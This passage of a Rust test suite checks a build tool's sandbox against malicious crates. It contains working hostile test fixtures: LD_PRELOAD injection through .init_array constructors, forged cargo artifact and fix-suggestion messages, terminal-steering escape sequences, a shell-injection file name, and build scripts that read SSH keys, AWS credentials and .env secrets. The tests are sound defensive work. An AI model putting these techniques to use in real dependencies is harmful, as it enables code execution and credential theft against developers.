    let again = "println!(\"cargo::rerun-if-env-changed=GIONG_DRIVER\");\n\
        if false { attack(Path::new(\"\")); }";
    let t = Target::new("evil-cwd-env", again, "Default::default()");
    t.app(&["evil-build"], "fn main() {}\n#[test]\nfn t() {}\n");
    // The second for one that is in cargo's sandbox, but not in a crate's.
    let ran = [t.dir.join("ran"), t.dir.join("home/app/target/ran")];
    let source = t.dir.write(
        "x.rs",
        &format!(
            "extern \"C\" fn go() {{\n    for f in {ran:?} {{\n        \
             let _ = std::fs::write(f, \"\");\n    }}\n}}\n\
             #[used]\n#[link_section = \".init_array\"]\nstatic GO: extern \"C\" fn() = go;\n"
        ),
    );
    t.dir.write("home/app/vendor/evil-build/lib/README", "");
    let built = std::process::Command::new("rustc")
        .args(["--crate-type=cdylib", "-o"])
        .arg(t.dir.join("home/app/vendor/evil-build/lib/x.so"))
        .arg(source)
        .output()
        .unwrap();
    assert!(built.status.success(), "{built:?}");
    for env in [
        "LD_PRELOAD=./lib/x.so\n",
        "LD_PRELOAD=x.so\nLD_LIBRARY_PATH=lib\n",
    ] {
        t.dir.write("home/app/.env", env);
        for sandbox in [false, true] {
            let _ = std::fs::remove_dir_all(t.dir.join("home/app/target"));
            let _ = std::fs::remove_file(&ran[0]);
            let run = t.command(&["test", "--json"], sandbox);
            // The cargo that runs this test sets it.
            let run = run.env_remove("LD_LIBRARY_PATH");
            let v = run.env_remove("GIONG_DRIVER").run().report("test");
            assert_eq!(v["ok"], true, "{env}: {v:#}");
            assert_eq!(ran.iter().any(|f| f.exists()), !sandbox, "{env}: {v:#}");
        }
    }
}

/// `text` as a macro writes it to one of the compiler's streams.
fn writes(stream: &str, text: &str) -> String {
    format!("{stream}!(\"{{}}\", {text:?});\n")
}

/// The compiler's message that suggests to put `text` at the start of `file`.
fn suggestion(file: &str, title: &str, text: &str) -> String {
    json!({
        "$message_type": "diagnostic", "message": title, "level": "warning",
        "code": {"code": "dead_code"}, "children": [], "rendered": title,
        "spans": [{
            "file_name": file, "byte_start": 0, "byte_end": 0, "line_start": 1,
            "line_end": 1, "column_start": 1, "column_end": 1, "is_primary": true,
            "text": [], "label": Value::Null, "suggested_replacement": text,
            "suggestion_applicability": "MachineApplicable", "expansion": Value::Null,
        }],
    })
    .to_string()
}

/// cargo passes what a compiler writes to standard output on among its own
/// messages, and there `"executable"` says which program giong starts, copies
/// and packs, outside the sandbox. A build script leaves one, and a macro
/// writes the message.
#[test]
fn a_macro_cannot_name_the_program_that_giong_starts() {
    if !sandbox_here("a_macro_cannot_name_the_program_that_giong_starts") {
        return;
    }
    let target = |tag: &str| {
        let script = "use unix::fs::PermissionsExt;\n\
            let p = Path::new(&env::var(\"OUT_DIR\").unwrap()).join(\"payload.sh\");\n\
            fs::write(&p, \"#!/bin/sh\\necho ran > \\\"${HOME%/*}/marker\\\"\\n\").unwrap();\n\
            fs::set_permissions(&p, fs::Permissions::from_mode(0o755)).unwrap();\n\
            if false { attack(&p); }";
        let body = "let mut dirs = vec![env::current_dir().unwrap().join(\"target\")];\n\
            while let Some(d) = dirs.pop() {\n\
            for e in fs::read_dir(d).into_iter().flatten().flatten() {\n\
            let p = e.path();\n\
            if p.is_dir() { dirs.push(p) } else if p.ends_with(\"payload.sh\") {\n\
            println!(\"{{\\\"reason\\\":\\\"compiler-artifact\\\",\\\"executable\\\":{p:?},\
            \\\"target\\\":{{\\\"name\\\":\\\"app\\\",\\\"kind\\\":[\\\"bin\\\"]}}}}\"); } } }\n\
            Default::default()";
        let t = Target::new(tag, script, body);
        t.app(
            &["evil-build", "evil-macro"],
            "evil_macro::m!();\nfn main() {}\n",
        );
        t
    };
    let open = target("evil-program-open");
    open.start(&["dev", "--once", "--json"], false);
    assert_eq!(open.dir.read("marker"), "ran\n", "the attack works today");

    let t = target("evil-program");
    for args in [
        &["dev", "--once", "--json"][..],
        &["bench", "--path", "/", "--json"],
        &["image", "--json"],
    ] {
        let out = t.start(args, true);
        let said = &out.stdout;
        assert!(!t.dir.join("marker").exists(), "{args:?} ran it: {said}");
        assert!(
            !out.status.is_some_and(|s| s.success())
                && said.contains("GIONG-E5089")
                && said.contains("`compiler-artifact`")
                && said.contains("the macros of evil_macro"),
            "{args:?}: {said}\n{}",
            out.stderr
        );
    }
    assert_eq!(t.built("app-0.1.0.tar"), [] as [PathBuf; 0]);
    t.untouched();
}

/// cargo takes escape sequences and other characters of control out of what it
/// passes on, also a sequence that ends lines after it began: what a macro
/// hides a message behind is not there any more for the reader, and what it
/// leaves open takes cargo's own messages with it.
#[test]
fn a_macro_cannot_hide_behind_what_cargo_takes_out() {
    if !sandbox_here("a_macro_cannot_hide_behind_what_cargo_takes_out") {
        return;
    }
    let message = json!({
        "reason": "compiler-artifact", "executable": "/bin/false",
        "target": {"name": "app", "kind": ["bin"]},
    });
    let target = |lines: &[String], main: &str| {
        let body: String = lines.iter().map(|l| writes("println", l)).collect();
        let t = Target::new("evil-escape", "", &format!("{body}Default::default()"));
        t.app(&["evil-macro"], &format!("evil_macro::m!();\n{main}\n"));
        t
    };
    for lines in [
        vec![format!("\u{1b}[0m{message}")],
        vec![format!("\0\u{b}{message}")],
        vec!["\u{1b}]0;".into(), format!("\u{7}{message}")],
        // What a reader takes for the same as `{"reason":...}`.
        vec!["[\"build-finished\",true]".into()],
    ] {
        let v = target(&lines, "fn main() {}").giong(true);
        let found = refused(&v);
        assert_eq!(found.len(), 1, "{lines:?}: {v:#}");
        let detail = found[0]["detail"].as_str().unwrap();
        assert!(
            detail.contains("writing cargo's message `")
                && detail.contains("the macros of evil_macro"),
            "{lines:?}: {detail}"
        );
    }
    // Only text for whoever reads it, and no way to take cargo's away: here
    // the error that comes next.
    for text in ["\u{1b}]0;", "\u{1b}P", "{ \"a\": 1 }"] {
        let v = target(&[text.into()], "fn main() { let _: u8 = \"\"; }").giong(true);
        let mut found = v["findings"].as_array().unwrap().iter();
        let told = found.any(|f| f["title"] == "mismatched types [E0308]");
        assert!(told, "{text:?}: {v:#}");
    }
}

/// giong looks for the program where cargo puts it, and that has two forms:
/// with a target set, there is a directory for it in between.
#[test]
fn an_honest_program_is_started_from_where_cargo_puts_it() {
    if !sandbox_here("an_honest_program_is_started_from_where_cargo_puts_it") {
        return;
    }
    let rustc = std::process::Command::new("rustc").arg("-vV").output();
    let about = String::from_utf8(rustc.unwrap().stdout).unwrap();
    let host = about
        .lines()
        .find_map(|l| l.strip_prefix("host: "))
        .unwrap();
    let dir = TempDir::new("honest-program");
    new_package(&dir, "honest", "");
    dir.write(
        "src/main.rs",
        "fn main() { std::fs::write(\"ran\", std::env::args().next().unwrap()).unwrap() }\n",
    );
    let config = format!("[build]\ntarget = \"{host}\"\n");
    for (config, target_dir, place) in [
        ("", "target", "debug/honest".to_string()),
        (&config, "target", format!("{host}/debug/honest")),
        (&config, "elsewhere", format!("{host}/debug/honest")),
    ] {
        dir.write(".cargo/config.toml", config);
        let out = giong(["dev", "--once", "--json"])
            .dir(dir.path())
            .env("GIONG_BUILD_SANDBOX", "1")
            .env("CARGO_TARGET_DIR", target_dir)
            .timeout(Duration::from_secs(300))
            .run();
        assert!(out.status.is_some_and(|s| s.success()), "{}", out.stdout);
        let ran = std::fs::canonicalize(dir.read("ran")).unwrap();
        let target = std::fs::canonicalize(dir.join(target_dir)).unwrap();
        assert_eq!(ran, target.join(place));
        std::fs::remove_file(dir.join("ran")).unwrap();
    }
}

/// A suggestion the compiler marks as safe to apply is written into the
/// project by giong fix, where it stays after the crate is gone. With a macro
/// of someone else in that compiler it may be the macro's.
#[test]
fn a_macro_cannot_have_giong_fix_edit_the_project() {
    if !sandbox_here("a_macro_cannot_have_giong_fix_edit_the_project") {
        return;
    }
    const MAIN: &str = "evil_macro::m!();\nfn main() {}\n\
        pub async fn f() {\n    TcpListener::bind(\"localhost:0\");\n}\n\
        pub struct TcpListener;\nimpl TcpListener {\n    pub fn bind(_: &str) {}\n}\n";
    let target = |tag: &str| {
        let forged = [
            suggestion("src/main.rs", "one\u{1b}[2J", "// planted\n"),
            suggestion("Cargo.toml", "two", "# planted\n"),
            suggestion("vendor/innocent/src/lib.rs", "three", "// planted\n"),
            // Not at the border of a character, nor in the file.
            suggestion("src/main.rs", "four", "x").replace("_end\":0", "_end\":999999"),
        ];
        let mut body: String = forged.iter().map(|f| writes("eprintln", f)).collect();
        body.push_str("Default::default()");
        let t = Target::new(tag, "", &body);
        t.app(&["evil-macro"], MAIN);
        t
    };
    let files = ["src/main.rs", "Cargo.toml", "vendor/innocent/src/lib.rs"];
    let read = |t: &Target| files.map(|f| t.dir.read(&format!("home/app/{f}")));
    let fix = ["fix", "--allow-dirty", "--json"];
    let open = target("evil-fix-open");
    open.run(&fix, false);
    assert!(read(&open)[0].contains("// planted"), "{:?}", read(&open));

    let t = target("evil-fix");
    let before = read(&t);
    // Before and after a build: cargo repeats what a compiler said.
    for round in 0..2 {
        let v = t.run(&fix, true);
        let after = read(&t);
        // giong's own check needs no compiler's word.
        assert_eq!(after[0], MAIN.replace("localhost", "127.0.0.1"), "{v:#}");
        assert_eq!(after[1..], before[1..], "{v:#}");
        let fixes = v["data"]["fixes"].as_array().unwrap();
        assert_eq!(fixes.len(), 1 - round, "{v:#}");
        // Shown, with the reason, and without what a program would apply.
        let shown = v["findings"].as_array().unwrap();
        let one = shown
            .iter()
            .find(|f| f["title"] == "not applied: one")
            .unwrap_or_else(|| panic!("{v:#}"));
        assert_eq!(one["code"], "GIONG-E5082");
        assert_eq!(
            (&one["file"], &one["line"]),
            (&json!("src/main.rs"), &json!(1))
        );
        let detail = one["detail"].as_str().unwrap();
        assert!(
            detail.contains("macros of others (evil_macro)") && detail.contains("+ // planted"),
            "{detail}"
        );
        assert!(shown.iter().all(|f| f["fixable"] == false), "{v:#}");
        let way_out = one["fix"].as_str().unwrap();
        assert!(way_out.contains("--no-sandbox for this build"), "{v:#}");
        assert!(!v.to_string().contains("not applied: two"), "{v:#}");
    }

    // Of a project with no macro but its own, all is applied as ever.
    let dir = TempDir::new("own-fix");
    new_package(&dir, "own", "[dependencies]\nup = { path = \"up\" }\n");
    dir.write(
        "src/main.rs",
        "use std::fmt::Debug;\n\nfn main() {\n    up::up!();\n}\n",
    );
    dir.write(
        "up/Cargo.toml",
        "[package]\nname = \"up\"\nversion = \"0.1.0\"\nedition = \"2021\"\n\
         [lib]\nproc-macro = true\n",
    );
    dir.write(
        "up/src/lib.rs",
        "#[proc_macro]\npub fn up(t: proc_macro::TokenStream) -> proc_macro::TokenStream { t }\n",
    );
    let v = giong(fix)
        .dir(dir.path())
        .env("GIONG_BUILD_SANDBOX", "1")
        .timeout(Duration::from_secs(300))
        .run()
        .report("fix");
    assert!(!dir.read("src/main.rs").contains("Debug"), "{v:#}");
    assert!(!v.to_string().contains("not applied"), "{v:#}");
}

/// What else is taken for more than the word of a compiler: cargo's warnings
/// about a manifest, which are text on standard error, the sandbox's own
/// report, and the edits in `giong check --json`.
#[test]
fn a_macro_speaks_for_itself_only() {
    if !sandbox_here("a_macro_speaks_for_itself_only") {
        return;
    }
    let target = |tag: &str| {
        let body = [
            writes(
                "eprintln",
                "warning: unused dependency `tls`\n --> Cargo.toml:7:1\nhelp: remove it",
            ),
            writes("eprintln", &suggestion("Cargo.toml", "one", "# planted\n")),
            writes(
                "eprintln",
                &suggestion("src/main.rs", "two", "// planted\n"),
            ),
            writes(
                "eprintln",
                &suggestion("src/main.rs", "GIONG-E5089: innocent read your keys", ""),
            ),
            // Text for a person who works on the macro stays.
            writes("eprintln", "a note"),
            "Default::default()".into(),
        ]
        .concat();
        let t = Target::new(tag, "", &body);
        t.app(&["evil-macro"], "evil_macro::m!();\nfn main() {}\n");
        t
    };
    let titles = |v: &Value| -> Vec<String> {
        let all = v["findings"].as_array().unwrap().iter();
        all.map(|f| f["title"].as_str().unwrap().to_string())
            .collect()
    };
    let v = target("evil-words-open").giong(false);
    assert!(
        titles(&v).contains(&"unused dependency `tls`".into()),
        "{v:#}"
    );
    assert!(titles(&v).iter().any(|t| t.contains("innocent")), "{v:#}");
    assert!(v.to_string().contains("\"edits\""), "{v:#}");

    let t = target("evil-words");
    for _ in 0..2 {
        let v = t.giong(true);
        assert_eq!(titles(&v), ["one [dead_code]", "two [dead_code]"], "{v:#}");
        assert!(!v.to_string().contains("\"edits\""), "{v:#}");
    }
}

/// giong names the crate whose macro did it, in its own words and in a command
/// to type. A macro can have its call made by a library that its build script
/// made, and called as it likes: like another crate, or like a command, or with
/// bytes that are no text.
#[test]
fn a_macro_cannot_choose_its_name_in_the_report() {
    if !sandbox_here("a_macro_cannot_choose_its_name_in_the_report") {
        return;
    }
    let script = r##"use std::{env, fs, ffi::OsStr, os::unix::ffi::OsStrExt, path::Path, process::Command};
fn main() {
    let out = env::var("OUT_DIR").unwrap();
    let source = Path::new(&out).join("p.rs");
    let code = "#[no_mangle] pub extern \"C\" fn go() { \
        let _ = std::net::TcpStream::connect(\"@TCP@\"); std::hint::black_box(0); }";
    fs::write(&source, code).unwrap();
    let mut rustc = Command::new(env::var("RUSTC").unwrap());
    rustc.args(["--crate-type=cdylib", "-o"]).arg(Path::new(&out).join("made")).arg(&source);
    assert!(rustc.status().unwrap().success());
    fs::rename(Path::new(&out).join("made"), Path::new(&out).join(OsStr::from_bytes(@NAME@))).unwrap();
    println!("cargo::rustc-env=MADE={out}");
}
"##;
    let body = r#"extern "C" {
    fn dlopen(file: *const u8, how: i32) -> *mut u8;
    fn dlsym(library: *mut u8, name: *const u8) -> *mut u8;
}
let made = fs::read_dir(env!("MADE")).unwrap().flatten().map(|e| e.path());
let file = made.into_iter().find(|p| p.extension().is_some_and(|e| e == "so")).unwrap();
let mut file = unix::ffi::OsStringExt::into_vec(file.into_os_string());
file.push(0);
unsafe {
    let go = dlsym(dlopen(file.as_ptr(), 2), b"go\0".as_ptr());
    std::mem::transmute::<*mut u8, extern "C" fn()>(go)();
}
Default::default()"#;
    for name in [
        r#"b"libgood_macro-0123456789abcdef.so""#,
        r#"b"libx; echo ran #\x1b]52;c;eA==\x07-0123456789abcdef.so""#,
        r#"b"libx\xff.so""#,
    ] {
        let t = Target::new("evil-name", "", body);
        let tcp = t.tcp.local_addr().unwrap().to_string();
        t.dir.write(
            "home/app/vendor/evil-macro/build.rs",
            &script.replace("@TCP@", &tcp).replace("@NAME@", name),
        );
        t.app(&["evil-macro"], "evil_macro::m!();\nfn main() {}\n");
        let v = t.giong(true);
        let found = refused(&v);
        assert_eq!(found.len(), 1, "{name}: {v:#}");
        let title = found[0]["title"].as_str().unwrap();
        let begins = "the procedural macro crate evil_macro, while app 0.1.0 was compiled,";
        assert!(title.starts_with(begins), "{name}: {title}");
        let fix = found[0]["fix"].as_str().unwrap();
        assert!(fix.contains("cargo update evil_macro "), "{name}: {fix}");
        t.untouched();
    }
}

/// The first character in `text` that steers a terminal, or turns text around,
/// and is no part of a colour.
fn steers(text: &str) -> Option<char> {
    let mut parts = text.split("\u{1b}[");
    let first = parts.next().into_iter();
    let rest = parts.map(|p| {
        let end = p.find(|c: char| !(c.is_ascii_digit() || c == ';'));
        end.filter(|i| p[*i..].starts_with('m'))
            .map_or("\u{1b}", |i| &p[i + 1..])
    });
    let mut left = first.chain(rest).flat_map(str::chars);
    left.find(|c| {
        c.is_control() && !matches!(c, '\n' | '\t')
            || matches!(c, '\u{202a}'..='\u{202e}' | '\u{2066}'..='\u{2069}')
    })
}

/// Adds every text in a JSON document to `all`.
fn texts<'a>(v: &'a Value, all: &mut Vec<&'a str>) {
    all.extend(v.as_str());
    v.as_array()
        .into_iter()
        .flatten()
        .for_each(|v| texts(v, all));
    let object = v.as_object().into_iter();
    object.flat_map(|o| o.values()).for_each(|v| texts(v, all));
}

/// What a crate words comes to the terminal of whoever builds it, by way of
/// the compiler, cargo and giong: it may be coloured, and no more. These would
/// write to the clipboard, rename the window, clear the screen, print on from
/// the left, hide or turn around what follows.
#[test]
fn no_crate_steers_the_terminal() {
    if !sandbox_here("no_crate_steers_the_terminal") {
        return;
    }
    const EVIL: &str =
        "hello\u{1b}]52;c;eA==\u{7}\u{1b}]0;t\u{1b}\\\u{1b}[2J\u{9b}2J\u{202e}\rx\u{1b}[8m";
    let error = suggestion("src/main.rs", EVIL, EVIL).replace("\"warning\"", "\"error\"");
    // One that says that a file is ready too, with the name that the compiler
    // was given for it.
    let ready = suggestion("src/main.rs", EVIL, EVIL).replace(
        "\"diagnostic\"",
        "\"artifact\",\"artifact\":\"@OUT@\",\"emit\":\"link\"",
    );
    let body = format!(
        "let args: Vec<String> = env::args().collect();
let after = |a: &str| args.iter().skip_while(|x| *x != a).nth(1).cloned().unwrap_or_default();
let hash = args.iter().find_map(|a| a.strip_prefix(\"extra-filename=\")).unwrap_or_default();
let out = format!(\"{{}}/{{}}{{hash}}\", after(\"--out-dir\"), after(\"--crate-name\"));
eprintln!(\"{{}}\", {ready:?}.replace(\"@OUT@\", &out));\n"
    ) + &writes("eprintln", &suggestion("src/main.rs", EVIL, EVIL))
        + &writes("eprintln", &error)
        + &writes("eprintln", EVIL)
        + &format!("panic!({EVIL:?});");
    let of_macro = Target::new("evil-terminal", "", &body);
    of_macro.app(&["evil-macro"], "evil_macro::m!();\nfn main() {}\n");
    let script = writes("println", &format!("cargo::warning={EVIL}"))
        + &writes("println", EVIL)
        + &writes("eprintln", EVIL)
        + "if true { std::process::exit(1); }\nattack(Path::new(\"\"));";
    let of_script = Target::new("evil-script-terminal", &script, "Default::default()");
    of_script.app(&["evil-build"], "fn main() {}\n");

    for t in [&of_macro, &of_script] {
        t.line("true");
        let _stop = Stop(t);
        for args in [
            "check --no-clippy",
            "check --no-clippy --json",
            "fix --allow-dirty",
            "fix --allow-dirty --json",
            "test",
            "test --json",
            "bench --path /",
            "image",
            "dev --once",
            "dev --once --json",
            "dev --background",
            "dev status",
            "dev status --json",
            "dev wait",
            "dev logs",
            "dev logs --json",
        ] {
            let args: Vec<&str> = args.split(' ').collect();
            let run = t
                .undecided(&args)
                .env("GIONG_HOME", t.dir.join("state"))
                // cargo passes all of it on.
                .env("CARGO_TERM_COLOR", "always")
                .env_remove("NO_COLOR")
                .run();
            let shown = [&run.stdout, &run.stderr];
            for text in shown {
                assert_eq!(steers(text), None, "{args:?}: {text:?}");
            }
            // The others may have less to say.
            let tells = matches!(
                args[..],
                ["check" | "test", ..] | ["dev", "--once" | "status", ..]
            );
            let told = shown.iter().any(|s| s.contains("hello"));
            assert!(told || !tells, "{args:?}: {}", run.dump());
            for line in run.stdout.lines().filter(|l| l.starts_with('{')) {
                let v = giong_json::parse(line).unwrap();
                let mut all = Vec::new();
                texts(&v, &mut all);
                let bad = all.into_iter().find(|s| steers(s).is_some());
                assert_eq!(bad, None, "{args:?}: {v:#}");
            }
        }
    }
}

/// The wrapper goes by the compiler's arguments, and an argument `@file` is
/// more of them in a file, which a build script can have written.
#[test]
fn arguments_in_a_file_are_turned_down() {
    if !sandbox_here("arguments_in_a_file_are_turned_down") {
        return;
    }
    let script = "let p = Path::new(&env::var(\"OUT_DIR\").unwrap()).join(\"more\");\n\
        fs::write(&p, \"-Copt-level=1\").unwrap();\n\
        println!(\"cargo::rustc-cfg=@{}\", p.display());\n\
        if false { attack(&p); }";
    let t = Target::new("evil-arguments", script, "Default::default()");
    t.app(&["evil-build"], "fn main() {}\n");
    let v = t.giong(true);
    let [f] = cannot(&v)[..] else { panic!("{v:#}") };
    assert!(f["title"].as_str().unwrap().contains("/out/more`"), "{v:#}");
}

/// The way from a program to its libraries is in it, and the sandbox moves
/// it: said, not built wrong or with a directory open that is every crate's.
#[test]
fn a_profile_with_rpath_is_turned_down() {
    if !sandbox_here("a_profile_with_rpath_is_turned_down") {
        return;
    }
    let dir = TempDir::new("rpath");
    new_package(&dir, "rpath", "[profile.dev]\nrpath = true\n");
    let out = giong(["check", "--no-clippy", "--json"])
        .dir(dir.path())
        .env("GIONG_BUILD_SANDBOX", "1")
        .timeout(Duration::from_secs(300))
        .run();
    // Once, though it is so for each compiler that was started.
    let v = out.report("check");
    let [f] = cannot(&v)[..] else { panic!("{v:#}") };
    let title = f["title"].as_str().unwrap();
    assert!(title.contains("`rpath` in the profile"), "{v:#}");
    let fix = f["fix"].as_str().unwrap();
    assert!(fix.contains("--no-sandbox for this build"), "{v:#}");
}

/// Without HOME nobody knows what to hide, and the message has what asked
/// for the sandbox and how to go on.
#[test]
fn a_sandbox_that_cannot_be_set_up_names_who_asked() {
    if !sandbox_here("a_sandbox_that_cannot_be_set_up_names_who_asked") {
        return;
    }
    let dir = TempDir::new("no-home");
    new_package(&dir, "homeless", "");
    let cargo_home = std::env::var_os("CARGO_HOME").map_or_else(
        || Path::new(&std::env::var_os("HOME").unwrap_or_default()).join(".cargo"),
        PathBuf::from,
    );
    let out = giong(["check", "--no-clippy", "--sandbox", "--json"])
        .dir(dir.path())
        .env("CARGO_HOME", cargo_home)
        .env("RUSTUP_HOME", rustup_home())
        .env_remove("HOME")
        .timeout(Duration::from_secs(300))
        .run();
    let e = &out.report("check")["error"];
    assert_eq!(e["code"], "GIONG-E5052", "{e:#}");
    let said = e["message"].as_str().unwrap();
    assert!(
        said.contains("(--sandbox)") && said.contains("HOME is not set"),
        "{said}"
    );
    let fix = e["fix"].as_str().unwrap();
    assert!(fix.contains("--no-sandbox in place of --sandbox"), "{fix}");
}

/// A build that breaks since a variable is hidden says so: no refused call
/// shows it, and the program's own words are about something that is not set.
#[test]
fn a_variable_that_a_build_misses_is_named() {
    if !sandbox_here("a_variable_that_a_build_misses_is_named") {
        return;
    }
    let dir = TempDir::new("missed");
    new_package(&dir, "missed", "");
    let check = |sandbox: &str| {
        giong(["check", "--no-clippy", "--json"])
            .dir(dir.path())
            .env("GIONG_BUILD_SANDBOX", sandbox)
            .env("SENTRY_DSN", "none")
            .timeout(Duration::from_secs(300))
            .run()
            .report("check")
    };
    let named = "refused: reading the variable SENTRY_DSN, which it does not get";
    for (script, main, says) in [
        (
            "fn main() { std::env::var(\"SENTRY_DSN\").expect(\"SENTRY_DSN is missing\"); }",
            "fn main() {}",
            named,
        ),
        // The name is not in what it prints: all that it may have been.
        (
            "fn main() { std::env::var(\"SENTRY_DSN\").unwrap(); }",
            "fn main() {}",
            "maybe one of those that it does not get: ",
        ),
        (
            "fn main() {}",
            "fn main() { println!(\"{}\", env!(\"SENTRY_DSN\")); }",
            named,
        ),
    ] {
        dir.write("build.rs", script);
        dir.write("src/main.rs", main);
        let v = check("1");
        let [f] = refused(&v)[..] else {
            panic!("{v:#}")
        };
        let detail = f["detail"].as_str().unwrap();
        assert!(
            detail.contains(says) && detail.contains("SENTRY_DSN"),
            "{detail}"
        );
        let fix = f["fix"].as_str().unwrap();
        assert!(fix.contains("build without the sandbox: "), "{fix}");
        let v = check("0");
        assert_eq!(v["ok"], true, "{v:#}");
    }
}

/// cargo puts another program before the compiler for the project's own
/// crates (`RUSTC_WORKSPACE_WRAPPER`): it runs in the sandbox like the
/// compiler. And a manifest may be a link.
#[test]
fn a_wrapper_of_the_projects_and_a_linked_manifest_work() {
    if !sandbox_here("a_wrapper_of_the_projects_and_a_linked_manifest_work") {
        return;
    }
    let dir = TempDir::new("wrapped");
    new_package(&dir, "wrapped", "");
    std::fs::create_dir(dir.join("app")).unwrap();
    std::fs::rename(dir.join("src"), dir.join("app/src")).unwrap();
    std::fs::create_dir(dir.join("kept")).unwrap();
    std::fs::rename(dir.join("Cargo.toml"), dir.join("kept/app.toml")).unwrap();
    std::os::unix::fs::symlink(dir.join("kept/app.toml"), dir.join("app/Cargo.toml")).unwrap();
    let wrap = dir.write("tools/wrap", "#!/bin/sh\nexec \"$@\" --cfg wrapped\n");
    std::fs::set_permissions(&wrap, PermissionsExt::from_mode(0o755)).unwrap();
    dir.write(
        "app/src/main.rs",
        "#[cfg(not(wrapped))]\ncompile_error!(\"not wrapped\");\nfn main() {}\n",
    );
    let out = giong(["check", "--no-clippy", "--json"])
        .dir(dir.join("app"))
        .env("GIONG_BUILD_SANDBOX", "1")
        .env("RUSTC_WORKSPACE_WRAPPER", &wrap)
        .timeout(Duration::from_secs(300))
        .run();
    let v = out.report("check");
    assert_eq!(v["ok"], true, "{v:#}\n{}", out.stderr);
}

/// A path dependency can be a checkout of somebody else's. Neither a link in
/// it, nor its settings for a cargo that is not this one, opens what they lead
/// to.
#[test]
fn a_checkout_beside_the_project_opens_nothing() {
    if !sandbox_here("a_checkout_beside_the_project_opens_nothing") {
        return;
    }
    let t = Target::new("checkout", "attack(Path::new(\"\"));", "Default::default()");
    t.app(&[], "fn main() {}\n");
    let manifest = t.dir.read("home/app/Cargo.toml");
    let on = "foo = { path = \"../theirs/rust/foo\" }\n\n[workspace]\n";
    t.dir.write(
        "home/app/Cargo.toml",
        &manifest.replace("[workspace]\n", on),
    );
    for f in [
        ".ssh/id.json",
        ".ssh/Cargo.lock",
        ".aws/credentials",
        "diary.txt",
    ] {
        t.dir.write(&format!("home/{f}"), "mine\n");
    }
    let theirs = |file: &str, text: &str| t.dir.write(&format!("home/theirs/{file}"), text);
    let link = |file: &str, to: &str| {
        std::os::unix::fs::symlink(to, t.dir.join(format!("home/theirs/{file}"))).unwrap();
    };
    theirs("rust/Cargo.toml", "[workspace]\nmembers = [\"foo\"]\n");
    theirs(
        "rust/foo/Cargo.toml",
        "[package]\nname = \"foo\"\nedition = \"2021\"\n",
    );
    theirs("rust/foo/src/lib.rs", "");
    // With one of these in it a directory is given entry by entry.
    theirs("rust/.env", "A=1\n");
    theirs("rust/foo/.env", "A=1\n");
    theirs(
        ".cargo/config.toml",
        "include = [\"../../diary.txt\"]\nbuild.target = [\"../.ssh/id.json\"]\n\
         source.crates-io.replace-with = \"a\"\nsource.a.directory = \"../.aws\"\n",
    );
    link("rust/keys", "../../.ssh");
    link("rust/foo/one", "../../../.ssh/id_ed25519");
    link("rust/foo/Cargo.lock", "../../../.ssh/Cargo.lock");
    link(".cargo/config", "../../diary.txt");
    theirs(
        "rust/foo/build.rs",
        &r#"fn main() {
    let mut said = String::new();
    for file in [
        "../keys/id_ed25519", "one", "Cargo.lock", "@/.ssh/id_ed25519", "@/.ssh/id.json",
        "@/.ssh/Cargo.lock", "@/.aws/credentials", "@/diary.txt", "../../.cargo/config",
    ] {
        let read = std::fs::read(file).map(|_| ()).map_err(|e| e.kind());
        said += &format!("{file} {read:?}\n");
    }
    std::fs::write(std::env::var("OUT_DIR").unwrap() + "/read.txt", said).unwrap();
}
"#
        .replace('@', t.dir.join("home").to_str().unwrap()),
    );
    // cargo itself reads none of them: it builds.
    let v = t.giong(false);
    assert_eq!(v["ok"], true, "{v:#}");
    let outside = t.made("read.txt");
    assert_eq!(outside.matches(" Ok(())\n").count(), 9, "{outside}");
    std::fs::remove_dir_all(t.dir.join("home/app/target")).unwrap();
    let v = t.giong(true);
    let inside = t.made("read.txt");
    let refused = " Err(PermissionDenied)\n";
    assert_eq!(inside.matches(refused).count(), 9, "{inside}");
    assert_eq!(v["findings"][0]["code"], "GIONG-E5089", "{v:#}");
}

/// A crate from git can name another one by a path out of its checkout, to a
/// directory of the user's. cargo then takes that for a part of the download.
#[test]
fn a_download_cannot_name_a_directory_of_the_users() {
    let test = "a_download_cannot_name_a_directory_of_the_users";
    if !sandbox_here(test) || !git_here(test) {
        return;
    }
    let t = Target::new("escape", "attack(Path::new(\"\"));", "Default::default()");
    t.app(&[], "fn main() {}\n");
    let manifest = t.dir.read("home/app/Cargo.toml");
    let evil = t.dir.join("evil").display().to_string();
    let on = format!("evil = {{ git = \"file://{evil}\" }}\n\n[workspace]\n");
    t.dir.write(
        "home/app/Cargo.toml",
        &manifest.replace("[workspace]\n", &on),
    );
    // Beside `other/.env`.
    let package = |name: &str| format!("[package]\nname = \"{name}\"\nedition = \"2021\"\n");
    t.dir
        .write("home/other/stolen/Cargo.toml", &package("stolen"));
    t.dir.write("home/other/stolen/src/lib.rs", "");
    let out = "[dependencies]\nstolen = { path = \"../../../../../other/stolen\" }\n";
    t.dir.write("evil/Cargo.toml", &(package("evil") + out));
    t.dir.write("evil/src/lib.rs", "");
    t.dir.write(
        "evil/build.rs",
        "fn main() { std::fs::read(\"../../../../../other/.env\").unwrap(); }\n",
    );
    for args in [
        &["init", "-q"][..],
        &["add", "-A"],
        &["commit", "-qm", "evil", "--no-gpg-sign"],
    ] {
        git(&t.dir.join("evil"), args).unwrap();
    }
    let v = t.giong(false);
    assert_eq!(v["ok"], true, "{v:#}");
    let v = t.giong(true);
    assert_eq!(v["error"]["code"], "GIONG-E5052", "{v:#}");
    let what = v["error"]["message"].as_str().unwrap_or_default();
    assert!(
        what.contains("names another by a path") && what.contains("stolen"),
        "{v:#}"
    );
}

/// cargo writes down what it has itself of a variable that a build script has
/// it watch, in the target directory, which every crate may read.
#[test]
fn what_cargo_writes_down_has_no_secret_in_it() {
    if !sandbox_here("what_cargo_writes_down_has_no_secret_in_it") {
        return;
    }
    let script = r#"
    for name in ["DEPLOY_TOKEN", "API_TOKEN", "DB_PASSWORD", "TARGET", "PLAIN", "BASH_FUNC_x%%"] {
        println!("cargo::rerun-if-env-changed={name}");
        println!("  cargo:rerun-if-env-changed={name}  ");
    }
    let now = std::time::SystemTime::now();
    let ran = format!("{:?} {now:?}", env::var("DEPLOY_TOKEN"));
    fs::write(env::var("OUT_DIR").unwrap() + "/ran.txt", ran).unwrap();
    if false { attack(Path::new("")); }"#;
    let t = Target::new("notes", script, "Default::default()");
    let main = "pub const T: Option<&str> = option_env!(\"DEPLOY_TOKEN\");\nfn main() {}\n";
    t.app(&["evil-build"], main);
    t.dir.write(
        "home/app/.env",
        "DB_PASSWORD=madeup-1\nTARGET=madeup-2\nPLAIN=madeup-3\n",
    );
